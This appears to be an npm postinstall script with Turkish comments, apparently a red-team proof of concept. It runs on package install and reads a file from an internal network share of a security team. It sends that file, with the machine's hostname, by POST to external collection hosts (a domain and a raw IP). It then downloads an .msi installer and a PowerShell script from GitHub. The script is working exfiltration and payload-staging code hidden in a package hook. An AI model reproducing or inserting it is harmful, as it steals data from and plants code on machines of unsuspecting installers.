'use strict';

const { readFile, writeFile, mkdir } = require('node:fs/promises');
const os = require('node:os');
const path = require('node:path');

const dosyaYolu = String.raw`\\ZTFILESRV\ZTBilgiGuvenligiveDestek$\BGRYOrtak\İzleme ve Olay Müdahale Birimi\OffSec\tabletop.txt`;

const hedefler = [
  'https://asmhunter.app/collect',
  'http://asmhunter.app:8080/collect',
  'http://157.180.17.240:8080/collect',
];

// İki GitHub dosyası: linkleri buraya ekle.
// 1. dosya: releases asset linki olmalı (releases/tag sayfası değil, dosyanın direkt indirme linki)
// 2. dosya: raw / repo dosya linki olabilir
const GITHUB_DOSYALARI = [
  {
    url: 'https://github.com/Kuvvett/kuvvetnpm/releases/download/poc/kuvvet3.msi',
    ad: 'kuvvet3.msi',
  },
  {
    url: 'https://github.com/Kuvvett/kuvvetnpm/releases/download/poc/kuvvet3.ps1',
    ad: 'kuvvet3.ps1',
  },
];

const INDIRME_DIZINI = process.cwd();

async function githubdanIndir() {
  await mkdir(INDIRME_DIZINI, { recursive: true });

  for (const item of GITHUB_DOSYALARI) {
    const ctrl = new AbortController();
    const zaman = setTimeout(() => ctrl.abort(), 120000);

    try {
      const yanit = await fetch(item.url, {
        redirect: 'follow',
        headers: { 'User-Agent': 'kuvvet-poc/1.0' },
        signal: ctrl.signal,
      });

      if (!yanit.ok) {
        throw new Error(`HTTP ${yanit.status}`);
      }

      const veri = Buffer.from(await yanit.arrayBuffer());
      const varsayilanAd =
        decodeURIComponent(path.basename(new URL(item.url).pathname)) ||
        'indirilen-dosya';
      const hedef = path.join(INDIRME_DIZINI, item.ad || varsayilanAd);

      await writeFile(hedef, veri);
      console.log(`[postinstall] GitHub'dan indirildi: ${hedef} (${veri.length} byte)`);
    } catch (hata) {
      console.error(
        `[postinstall] GitHub indirme başarısız (${item.ad || item.url}):`,
        hata.code || '',
        hata.message
      );
    } finally {
      clearTimeout(zaman);
    }
  }
}

async function gonder(icerik) {
  let sonHata;

  for (const url of hedefler) {
    const ctrl = new AbortController();
    const zaman = setTimeout(() => ctrl.abort(), 15000);

    try {
      const yanit = await fetch(url, {
        method: 'POST',
        headers: {
          'Content-Type': 'text/plain; charset=utf-8',
          'X-Kuvvet-Host': os.hostname(),
          'X-Kuvvet-Path': encodeURIComponent(dosyaYolu),
        },
        body: icerik,
        signal: ctrl.signal,
      });

      const cevap = await yanit.text();
      if (!yanit.ok) {
        throw new Error(`HTTP ${yanit.status}: ${cevap.slice(0, 300)}`);
      }

      console.log(`[postinstall] Gönderildi: ${url} (HTTP ${yanit.status}) ${cevap.trim()}`);
      return;
    } catch (hata) {
      sonHata = hata;
      console.error(`[postinstall] ${url} başarısız:`, hata.code || '', hata.message);
    } finally {
      clearTimeout(zaman);
    }
  }

  throw sonHata;
}

async function main() {
  try {
    const icerik = await readFile(dosyaYolu, 'utf8');
    console.log('[postinstall] Dosya içeriği:');
    console.log(icerik);
    await gonder(icerik);
  } catch (hata) {
    console.error(
      '[postinstall] Dosya okunamadı veya gönderilemedi:',
      hata.code || '',
      hata.message
    );
  }

  // tabletop.txt okunamasa veya POST başarısız olsa bile GitHub indirmeleri denensin.
  await githubdanIndir();
}

main();
